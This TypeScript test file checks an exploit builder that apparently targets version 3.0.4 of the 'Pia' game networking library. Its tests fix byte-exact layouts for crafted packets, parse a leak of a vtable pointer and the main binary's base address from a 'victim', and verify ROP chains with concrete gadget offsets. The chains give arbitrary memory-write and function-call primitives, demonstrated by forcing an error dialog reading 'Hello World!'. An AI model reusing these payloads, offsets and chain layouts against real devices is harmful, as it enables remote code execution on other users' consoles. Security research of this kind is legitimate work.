import * as assert from "node:assert/strict";
import { test } from "node:test";
import { TYPE2_MAGIC } from "../../../src/core/constants.ts";
import { buildApplicationErrorArg } from "../../../src/core/error_arg.ts";
import { buildType3Request, makeType2Packet, protoHeader, type WValues } from "../../../src/core/wire.ts";
import {
  buildPlainPiaPacket,
  buildV304CreationPacket,
  buildV304EchoPacket,
  buildV304Type3Packet,
  parseStationAckPlaintext,
  parseV304EchoReplyPlaintext,
  parseV304Type3ReplyPlaintext,
  unwrapPiaReply
} from "../../../src/versions/v304/packets.ts";
import {
  buildV304B1Packet,
  buildV304B1Payload,
  buildV304B1PayloadFromStores,
  buildV304B1SurvivableCallPayload,
  buildV304B1SurvivableWritePayload,
  maxTextLengthV304B1
} from "../../../src/versions/v304/rop.ts";
import { V304_CHAIN, V304_PROFILE } from "../../../src/versions/index.ts";

const MAIN_BASE = 0x8504000n;
const W: WValues = {
  w20: 0xc0a8016c0000c000n,
  w28: 0x18083206,
  w2c: 0x016cc000
};

test("v3.0.4 plaintext type-3 request builder has exact 0x4c layout and flags 0x01", () => {
  const packet = buildV304Type3Packet("192.168.1.108", 0xc000);
  assert.equal(packet.length, 0x4c);
  assert.deepEqual(packet.subarray(0, 4), TYPE2_MAGIC);
  assert.equal(packet[4], 1);
  assert.deepEqual(packet.subarray(5, 0x24), Buffer.alloc(0x1f));
  assert.equal(packet[0x24], 0x01);
  assert.equal(packet.readUInt16BE(0x25), 0x10);
  assert.equal(packet.readBigUInt64BE(0x27), 0n);
  assert.equal(packet.readBigUInt64BE(0x2f), 0n);
  assert.equal(packet.readUInt16BE(0x37), 0x4400);
  assert.deepEqual(packet.subarray(0x39, 0x3c), Buffer.alloc(3));
  const body = packet.subarray(0x3c);
  assert.equal(body.length, 0x10);
  assert.equal(body[0], 3);
  assert.deepEqual(body.subarray(1, 0x0c), Buffer.alloc(0x0b));
  assert.equal(body.readUInt32BE(0x0c), 0x016cc000);
  assert.equal(buildV304Type3Packet("192.168.1.108", 0xc003).readUInt32BE(0x48), 0x016cc003);
  assert.throws(() => buildV304Type3Packet("192.168.1.108", 0x10000), /u16 range/);

  // flags=0x01 preserves the UDP source StationAddress so the type-3 reply can be sent back.
  assert.equal(buildType3Request("192.168.1.108", 0xc000)[0], 0x01);
  assert.equal(packet.subarray(0x24).toString("hex"), buildType3Request("192.168.1.108", 0xc000).toString("hex"));
  assert.equal(buildPlainPiaPacket(Buffer.alloc(0x59c)).length, 0x5c0);
  assert.throws(() => buildPlainPiaPacket(Buffer.alloc(0x59d)), /exceeds max raw length/);
});

test("unwrapPiaReply handles plaintext type-1 and encrypted type-2 replies", () => {
  const key = Buffer.alloc(16, 0x33);
  const payload = Buffer.concat([protoHeader(0x10, 0x4400, { flags: 0x05 }), Buffer.alloc(0x10, 0x5a)]);
  const plainPacket = buildPlainPiaPacket(payload);
  assert.deepEqual(unwrapPiaReply(plainPacket, key, ["127.0.0.1"]), payload);

  const encrypted = makeType2Packet(payload, key, "127.0.0.1", 0x0102030405060101n, 0);
  assert.deepEqual(unwrapPiaReply(encrypted.packet, key, ["192.168.1.108", "127.0.0.1"]), encrypted.plaintext);

  // Outbound reply IV uses the victim LAN IPv4; candidate order must try it first.
  const outbound = makeType2Packet(payload, key, "192.168.1.108", 1n, 0);
  assert.deepEqual(unwrapPiaReply(outbound.packet, key, ["127.0.0.1", "192.168.1.108"]), outbound.plaintext);

  assert.throws(
    () => unwrapPiaReply(encrypted.packet, Buffer.alloc(16, 0x44), ["192.168.1.108", "127.0.0.1"]),
    /decryption failed/i
  );
  const badTag = Buffer.from(encrypted.packet);
  badTag[0x20] ^= 0x01;
  assert.throws(() => unwrapPiaReply(badTag, key, ["192.168.1.108", "127.0.0.1"]), /decryption failed/i);
  assert.throws(() => unwrapPiaReply(Buffer.alloc(0x30), key, ["127.0.0.1"]), /Not a Pia/);
  const badType = Buffer.from(plainPacket);
  badType[4] = 3;
  assert.throws(() => unwrapPiaReply(badType, key, ["127.0.0.1"]), /Not a Pia/);
});

test("parseV304Type3ReplyPlaintext reads W20/W28/W2c and requires body[0]==4", () => {
  const body = Buffer.alloc(0x56);
  body[0] = 4;
  body.writeBigUInt64BE(0xc0a8016c0000c000n, 0x16);
  body.writeUInt32BE(0x18083206, 0x1e);
  body.writeUInt32BE(0x016cc000, 0x22);
  const message = Buffer.concat([protoHeader(body.length, 0x4400, { flags: 0x05 }), body]);
  assert.deepEqual(parseV304Type3ReplyPlaintext(message), {
    w20: 0xc0a8016c0000c000n,
    w28: 0x18083206,
    w2c: 0x016cc000
  });
  assert.equal(parseV304Type3ReplyPlaintext(message.subarray(0, 0x18 + 0x25)), null);

  const wrongType = Buffer.from(message);
  wrongType[0x18] = 3;
  assert.equal(parseV304Type3ReplyPlaintext(wrongType), null);

  const wrongProto = Buffer.concat([protoHeader(body.length, 0x1800), body]);
  assert.equal(parseV304Type3ReplyPlaintext(wrongProto), null);
});

test("buildV304CreationPacket has exact 0x93 layout, UID and unique descriptor fields", () => {
  const packet0 = buildV304CreationPacket(W.w20, 0);
  assert.equal(packet0.length, 0x93);
  assert.deepEqual(packet0.subarray(0, 4), TYPE2_MAGIC);
  assert.equal(packet0[4], 1);
  assert.deepEqual(packet0.subarray(5, 0x24), Buffer.alloc(0x1f));
  assert.equal(packet0[0x24], 0x01);
  assert.equal(packet0.readUInt16BE(0x25), 0x57);
  assert.equal(packet0.readBigUInt64BE(0x27), 0n);
  assert.equal(packet0.readBigUInt64BE(0x2f), 0n);
  assert.equal(packet0.readUInt16BE(0x37), 0x1400);
  assert.deepEqual(packet0.subarray(0x39, 0x3c), Buffer.alloc(3));
  const body0 = packet0.subarray(0x3c);
  assert.equal(body0.length, 0x57);
  assert.deepEqual(body0.subarray(0, 4), Buffer.from([1, 0, 8, 0]));
  assert.equal(body0.readBigUInt64BE(4), W.w20);
  assert.deepEqual(body0.subarray(0x0c, 0x11), Buffer.alloc(5));
  // Descriptor subrecords start at body+0x11 (two 0x23-byte records).
  assert.deepEqual(body0.subarray(0x11, 0x11 + 0x12), Buffer.alloc(0x12));
  assert.equal(body0.readUInt32BE(0x11 + 0x12), 0x1000);
  assert.deepEqual(body0.subarray(0x11 + 0x16, 0x11 + 0x23), Buffer.alloc(0x0d));
  assert.deepEqual(body0.subarray(0x34, 0x34 + 0x12), Buffer.alloc(0x12));
  assert.equal(body0.readUInt32BE(0x34 + 0x12), 0x2000);
  assert.deepEqual(body0.subarray(0x34 + 0x16, 0x57), Buffer.alloc(0x0d));

  const packet5 = buildV304CreationPacket(W.w20, 5);
  const packet6 = buildV304CreationPacket(W.w20, 6);
  const body5 = packet5.subarray(0x3c);
  const body6 = packet6.subarray(0x3c);
  assert.equal(body5.readUInt32BE(0x23), 0x1005);
  assert.equal(body5.readUInt32BE(0x46), 0x2005);
  assert.equal(body6.readUInt32BE(0x23), 0x1006);
  assert.equal(body6.readUInt32BE(0x46), 0x2006);
  assert.notDeepEqual(packet5, packet6);
  // Only the two unique u32 descriptor fields differ between indices.
  const normalized5 = Buffer.from(body5);
  const normalized6 = Buffer.from(body6);
  normalized5.fill(0, 0x23, 0x27);
  normalized6.fill(0, 0x23, 0x27);
  normalized5.fill(0, 0x46, 0x4a);
  normalized6.fill(0, 0x46, 0x4a);
  assert.deepEqual(normalized5, normalized6);
  assert.throws(() => buildV304CreationPacket(W.w20, -1), /non-negative integer/);
});

test("buildV304EchoPacket has exact 0x5c0 raw geometry and sub-message offsets", () => {
  const packet = buildV304EchoPacket(W.w20);
  assert.equal(packet.length, 0x5c0);
  assert.deepEqual(packet.subarray(0, 4), TYPE2_MAGIC);
  assert.equal(packet[4], 1);
  assert.deepEqual(packet.subarray(5, 0x24), Buffer.alloc(0x1f));

  // Sub-message #1 at payload o=0 (dg 0x24), L1=0x560, body at dg 0x3c.
  assert.equal(packet[0x24], 0x01);
  assert.equal(packet.readUInt16BE(0x25), 0x560);
  assert.equal(packet.readUInt16BE(0x24 + 0x13), 0x1400);
  assert.equal(packet[0x3c], 3);
  assert.deepEqual(packet.subarray(0x3d, 0x59c), Buffer.alloc(0x55f));

  // Sub-message #2 at payload o=0x578 (dg 0x59c), L=0xc, body at dg 0x5b4.
  assert.equal(packet[0x59c], 0x01);
  assert.equal(packet.readUInt16BE(0x59d), 0x0c);
  assert.equal(packet.readUInt16BE(0x59c + 0x13), 0x1400);
  const body2 = packet.subarray(0x5b4);
  assert.equal(body2.length, 0x0c);
  assert.deepEqual(body2.subarray(0, 4), Buffer.from([1, 0, 8, 0]));
  assert.equal(body2.readBigUInt64BE(4), W.w20);
  assert.equal(0x24 + 0x578 + 0x18 + 0x0c, 0x5c0);
  assert.equal(0x59c + 0x18 + 0x0c, 0x5c0);
});

test("parseV304EchoReplyPlaintext extracts vptr and main_base (dynamic example)", () => {
  const body = Buffer.alloc(0x11);
  body[0] = 2;
  body[1] = 1;
  body[2] = 8;
  body[3] = 0;
  body[4] = 0;
  body.writeBigUInt64BE(0x000000000060757dn, 5);
  body.writeUInt32BE(0x09000000, 0x0d);
  const message = Buffer.concat([protoHeader(body.length, 0x1400, { flags: 0x01 }), body]);
  const leak = parseV304EchoReplyPlaintext(message);
  assert.deepEqual(leak, { vptr: 0x097d7560n, mainBase: 0x08504000n });

  const badBody0 = Buffer.from(message);
  badBody0[0x18] = 3;
  assert.equal(parseV304EchoReplyPlaintext(badBody0), null);

  const badBody2 = Buffer.from(message);
  badBody2[0x1a] = 9;
  assert.equal(parseV304EchoReplyPlaintext(badBody2), null);

  // Low12 = 0x561 / unaligned main_base must be rejected.
  const unalignedBody = Buffer.from(body);
  unalignedBody.fill(0, 5, 13);
  unalignedBody.writeBigUInt64BE(0x000000000061757dn, 5);
  const unaligned = Buffer.concat([protoHeader(unalignedBody.length, 0x1400), unalignedBody]);
  assert.equal(parseV304EchoReplyPlaintext(unaligned), null);

  const tooShortBody = Buffer.alloc(0x10);
  tooShortBody[0] = 2;
  tooShortBody[1] = 1;
  tooShortBody[2] = 8;
  const tooShort = Buffer.concat([protoHeader(tooShortBody.length, 0x1400), tooShortBody]);
  assert.equal(parseV304EchoReplyPlaintext(tooShort), null);

  const wrongProto = Buffer.concat([protoHeader(body.length, 0x1800), body]);
  assert.equal(parseV304EchoReplyPlaintext(wrongProto), null);
});

test("parseStationAckPlaintext parses StationProtocol type-5 ACK body", () => {
  const body = Buffer.from([5, 0, 0, 0, 0x12, 0x34, 0x56, 0x78]);
  const message = Buffer.concat([protoHeader(body.length, 0x1400, { flags: 0x01 }), body]);
  assert.deepEqual(parseStationAckPlaintext(message), { checksum: 0x12345678 });

  const wrongType = Buffer.from(message);
  wrongType[0x18] = 2;
  assert.equal(parseStationAckPlaintext(wrongType), null);

  const shortBody = Buffer.concat([protoHeader(7, 0x1400), Buffer.from([5, 0, 0, 0, 1, 2, 3])]);
  assert.equal(parseStationAckPlaintext(shortBody), null);

  const wrongProto = Buffer.concat([protoHeader(body.length, 0x1800), body]);
  assert.equal(parseStationAckPlaintext(wrongProto), null);
});

test("buildV304B1Payload Hello World! matches unified SDK-gadget frame layout and addresses", () => {
  const S = MAIN_BASE + 0x129b000n;
  assert.equal(S, 0x979f000n);
  const b1 = buildV304B1Payload("Hello World!", MAIN_BASE);
  assert.equal(b1.storeCount, 6);
  assert.equal(b1.maxStores, 13);
  assert.equal(b1.innerLen, 0x478);
  assert.equal(b1.bodyLen, 0x490);
  assert.equal(b1.rawLen, 0x4cc);
  assert.equal(b1.payload.length, 0x478);
  assert.equal(b1.scratch, S);
  assert.equal(b1.showApplicationError, 0xa067770n);
  assert.equal(b1.park, 0x9f70794n); // main + sdk_delta + 0x23794 (SDK b . loop)
  assert.equal(b1.storeGadget, 0x8577c40n);
  assert.equal(b1.call3Gadget, 0xa2e7068n); // main + sdk_delta + 0x39a068 (SDK call gadget)
  assert.equal(b1.stores.length, 6);

  const expectedStores = buildApplicationErrorArg("Hello World!").stores;
  assert.deepEqual(b1.stores, expectedStores);
  assert.deepEqual(expectedStores, [
    { offset: 0x000, value: 0x0000000000000102n },
    { offset: 0x008, value: 0x552d6e6500000001n },
    { offset: 0x010, value: 0x6c6c654800000053n },
    { offset: 0x018, value: 0x21646c726f57206fn },
    { offset: 0x810, value: 0x6c6c654800000000n },
    { offset: 0x818, value: 0x21646c726f57206fn }
  ]);

  const p = b1.payload;
  assert.deepEqual(p.subarray(0x320, 0x324), Buffer.alloc(4));
  assert.equal(p.readBigUInt64LE(0x328), 0n);
  assert.equal(p.readBigUInt64LE(0x338), 0xa067770n); // saved x22 = ShowApplicationError
  assert.equal(p.readBigUInt64LE(0x340), 0n);
  assert.equal(p.readBigUInt64LE(0x348), 0x0000000000000102n); // saved x20 = store0 value
  assert.equal(p.readBigUInt64LE(0x350), S); // saved x19 = store0 address
  assert.equal(p.readBigUInt64LE(0x358), 0n);
  assert.equal(p.readBigUInt64LE(0x360), 0x8577c40n); // saved x30 = store gadget

  const values = [
    0x0000000000000102n,
    0x552d6e6500000001n,
    0x6c6c654800000053n,
    0x21646c726f57206fn,
    0x6c6c654800000000n,
    0x21646c726f57206fn
  ];
  const offsets = [0x00, 0x08, 0x10, 0x18, 0x810, 0x818];
  for (let i = 1; i < 6; i += 1) {
    const base = 0x368 + (i - 1) * 0x20;
    assert.equal(p.readBigUInt64LE(base + 0x00), values[i]);
    assert.equal(p.readBigUInt64LE(base + 0x08), S + BigInt(offsets[i]));
    assert.equal(p.readBigUInt64LE(base + 0x10), 0n);
    assert.equal(p.readBigUInt64LE(base + 0x18), 0x8577c40n);
  }
  assert.equal(0x368 + 5 * 0x20, 0x408);
  assert.equal(p.readBigUInt64LE(0x400), 0x8577c40n);
  assert.equal(p.readBigUInt64LE(0x368 + 5 * 0x20 + 0x18), 0xa2e7068n);

  // Post-last-store frame at B+0x408: x20=ShowApp, x19=S, x29=0, x30=unified call gadget.
  assert.equal(p.readBigUInt64LE(0x408), 0xa067770n);
  assert.equal(p.readBigUInt64LE(0x410), S);
  assert.equal(p.readBigUInt64LE(0x418), 0n);
  assert.equal(p.readBigUInt64LE(0x420), 0xa2e7068n);

  // Final SDK-call frame Q = B+0x428 .. B+0x477: x29=[Q+0x10]=0, x30=[Q+0x18]=park.
  assert.equal(0x368 + 6 * 0x20, 0x428);
  const Q = 0x428;
  for (const delta of [0x00, 0x08, 0x10, 0x20, 0x28, 0x30, 0x38, 0x40, 0x48]) {
    assert.equal(p.readBigUInt64LE(Q + delta), 0n);
  }
  assert.equal(p.readBigUInt64LE(Q + 0x18), 0x9f70794n);
  assert.equal(p.readBigUInt64LE(0x470), 0n);
  assert.equal(Q + 0x50, b1.innerLen);

  const packet = buildV304B1Packet(b1.payload);
  assert.equal(packet.length, 0x4cc);
  assert.deepEqual(packet.subarray(0, 4), TYPE2_MAGIC);
  assert.equal(packet[4], 1);
  assert.deepEqual(packet.subarray(5, 0x24), Buffer.alloc(0x1f));
  assert.equal(packet[0x24], 0x05);
  assert.equal(packet.readUInt16BE(0x25), 0x490);
  assert.equal(packet.readBigUInt64BE(0x27), 0n);
  assert.equal(packet.readBigUInt64BE(0x2f), 0n);
  assert.equal(packet.readUInt16BE(0x37), 0x4400);
  const lanBody = packet.subarray(0x3c, 0x54);
  assert.equal(lanBody.length, 0x18);
  assert.equal(lanBody[0], 6);
  assert.deepEqual(lanBody.subarray(1, 0x0c), Buffer.alloc(0x0b));
  assert.deepEqual(lanBody.subarray(0x0c, 0x12), Buffer.alloc(6));
  assert.equal(lanBody[0x12], 0);
  assert.equal(lanBody[0x13], 0);
  assert.equal(lanBody.readUInt32BE(0x14), 0x478);
  assert.deepEqual(packet.subarray(0x54), b1.payload);
  assert.equal(0x54 + 0x478, packet.length);
});

test("v3.0.4 B-1 preflight enforces text/frame/store bounds", () => {
  assert.equal(maxTextLengthV304B1(), 36);
  assert.equal(V304_CHAIN.b1MaxTextBytesForBothFields, 36);
  assert.throws(() => buildV304B1Payload("x".repeat(37), MAIN_BASE), /requires 14 qword store frames/);
  assert.throws(() => buildV304B1Payload("caf\u00e9", MAIN_BASE), /ASCII/);

  const accepted = buildV304B1Payload("x".repeat(36), MAIN_BASE);
  assert.equal(accepted.storeCount, 12);
  assert.equal(accepted.innerLen, 0x538);
  assert.equal(accepted.bodyLen, 0x550);
  assert.equal(accepted.rawLen, 0x58c);
  assert.ok(accepted.rawLen <= 0x5c0);
  assert.equal(buildV304B1Packet(accepted.payload).length, 0x58c);

  assert.throws(() => buildV304B1Packet(Buffer.alloc(V304_CHAIN.b1MaxInnerLen + 1)), /exceeds max/);
});

test("v3.0.4 B-1 store-frame arithmetic holds for N=1..13 and N=14 is rejected", () => {
  for (let n = 1; n <= 13; n += 1) {
    const stores = Array.from({ length: n }, (_, i) => ({
      offset: i * 8,
      value: BigInt(i + 1)
    }));
    const built = buildV304B1PayloadFromStores(stores, MAIN_BASE);
    assert.equal(built.storeCount, n);
    assert.equal(built.innerLen, 0x3b8 + 0x20 * n);
    assert.equal(built.payload.length, built.innerLen);
    assert.equal(built.rawLen, 0x54 + built.innerLen);
    assert.ok(built.rawLen <= 0x5c0);
    const q = 0x368 + n * 0x20;
    assert.equal(q + 0x50, built.innerLen);
    assert.equal(q + 0x4f, 0x3b7 + 0x20 * n);
    assert.equal(q + 0x4f, built.innerLen - 1);
    assert.equal(built.payload.readBigUInt64LE(q + 0x18), 0x9f70794n);
    assert.equal(built.payload.readBigUInt64LE(q + 0x48), 0n);
    const post = q - 0x20;
    assert.equal(built.payload.readBigUInt64LE(post + 0x00), 0xa067770n);
    assert.equal(built.payload.readBigUInt64LE(post + 0x08), built.scratch);
    assert.equal(built.payload.readBigUInt64LE(post + 0x18), 0xa2e7068n);
    assert.equal(built.call3Gadget, MAIN_BASE + 0x1de3068n);
    assert.equal(built.park, MAIN_BASE + 0x1a6c794n);
  }
  const tooMany = Array.from({ length: 14 }, (_, i) => ({ offset: i * 8, value: 1n }));
  assert.throws(() => buildV304B1PayloadFromStores(tooMany, MAIN_BASE), /fits at most 13 stores/);
});

test("v3 V3-A clean qword write payload matches agent312 §2.3 layout exactly", () => {
  const value = 0x1122334455667788n;
  const S = MAIN_BASE + 0x129b000n;
  const w = buildV304B1SurvivableWritePayload(MAIN_BASE, value);
  assert.equal(w.innerLen, 0x390);
  assert.equal(w.bodyLen, 0x3a8);
  assert.equal(w.rawLen, 0x3e4);
  assert.equal(w.payload.length, 0x390);
  assert.equal(w.survivableWrite, true);
  assert.equal(w.writeValue, value);
  assert.equal(w.writeAddr, S);
  assert.equal(w.writeAddrRelative, 0x129b000n);
  assert.equal(w.storeGadget, MAIN_BASE + 0x73c40n);
  assert.equal(w.popG2, MAIN_BASE + 0x10ccn);

  const p = w.payload;
  assert.deepEqual(p.subarray(0x320, 0x324), Buffer.alloc(4));
  assert.ok(p.subarray(0x000, 0x320).equals(Buffer.alloc(0x320)));
  for (const off of [0x324, 0x328, 0x330, 0x338, 0x340, 0x358]) {
    assert.equal(p.readBigUInt64LE(off), 0n);
  }
  assert.equal(p.readBigUInt64LE(0x348), value); // saved x20 = value
  assert.equal(p.readBigUInt64LE(0x350), S); // saved x19 = abs target
  assert.equal(p.readBigUInt64LE(0x360), MAIN_BASE + 0x73c40n); // saved x30 = storeX20
  // U = B+0x368: U+0x00..U+0x17 zero, U+0x18 popG2, U+0x20..U+0x27 zero.
  for (const delta of [0x00, 0x08, 0x10]) {
    assert.equal(p.readBigUInt64LE(0x368 + delta), 0n);
  }
  assert.equal(p.readBigUInt64LE(0x368 + 0x18), MAIN_BASE + 0x10ccn);
  assert.equal(p.readBigUInt64LE(0x368 + 0x20), 0n);
  assert.equal(p.readBigUInt64LE(0x368 + 0x20), 0n);
  assert.equal(p.length, 0x368 + 0x28); // U+0x28..U+0x2f (update saved regs) untouched

  // Custom main-relative target.
  const custom = buildV304B1SurvivableWritePayload(MAIN_BASE, value, 0x1362f00n);
  assert.equal(custom.payload.readBigUInt64LE(0x350), MAIN_BASE + 0x1362f00n);
  assert.equal(custom.writeAddrRelative, 0x1362f00n);
  // Options-object third argument defaults to the profile scratch.
  const viaOptions = buildV304B1SurvivableWritePayload(MAIN_BASE, value, { profile: V304_PROFILE });
  assert.deepEqual(viaOptions.payload, w.payload);
  assert.throws(() => buildV304B1SurvivableWritePayload(MAIN_BASE, value, 0x129b001n), /8-byte aligned/);

  const packet = buildV304B1Packet(w.payload);
  assert.equal(packet.length, 0x3e4);
  assert.equal(packet[4], 1);
  assert.equal(packet[0x24], 0x05);
  assert.equal(packet.readUInt16BE(0x25), 0x3a8);
  assert.equal(packet.readUInt16BE(0x37), 0x4400);
  assert.equal(packet[0x3c], 6);
  assert.equal(packet.readUInt32BE(0x3c + 0x14), 0x390);
  assert.deepEqual(packet.subarray(0x54), p);
});

test("v3 V3-B clean one-arg call payload matches agent312 §2.4 layout exactly", () => {
  const S = MAIN_BASE + 0x129b000n;
  const call = buildV304B1SurvivableCallPayload(MAIN_BASE, 0x1b63770, S);
  assert.equal(call.innerLen, 0x390);
  assert.equal(call.bodyLen, 0x3a8);
  assert.equal(call.rawLen, 0x3e4);
  assert.equal(call.payload.length, 0x390);
  assert.equal(call.survivableCall, true);
  assert.equal(call.callTarget, MAIN_BASE + 0x1b63770n);
  assert.equal(call.callTargetRelative, 0x1b63770n);
  assert.equal(call.callArg, S);
  assert.equal(call.call3Gadget, MAIN_BASE + 0x1de3068n);
  assert.equal(call.popG2, MAIN_BASE + 0x10ccn);

  const p = call.payload;
  assert.deepEqual(p.subarray(0x320, 0x324), Buffer.alloc(4));
  assert.equal(p.readBigUInt64LE(0x348), MAIN_BASE + 0x1b63770n); // function address
  assert.equal(p.readBigUInt64LE(0x350), S); // x0 argument
  assert.equal(p.readBigUInt64LE(0x358), 0n);
  assert.equal(p.readBigUInt64LE(0x360), MAIN_BASE + 0x1de3068n); // SDK call gadget
  for (const delta of [0x00, 0x08, 0x10]) {
    assert.equal(p.readBigUInt64LE(0x368 + delta), 0n);
  }
  assert.equal(p.readBigUInt64LE(0x368 + 0x18), MAIN_BASE + 0x10ccn); // popG2
  assert.equal(p.readBigUInt64LE(0x368 + 0x20), 0n);
  for (const off of [0x338, 0x340, 0x358]) {
    assert.equal(p.readBigUInt64LE(off), 0n);
  }

  const packet = buildV304B1Packet(call.payload);
  assert.equal(packet.length, 0x3e4);
  assert.equal(packet.readUInt16BE(0x25), 0x3a8);
  assert.deepEqual(packet.subarray(0x54), p);
});
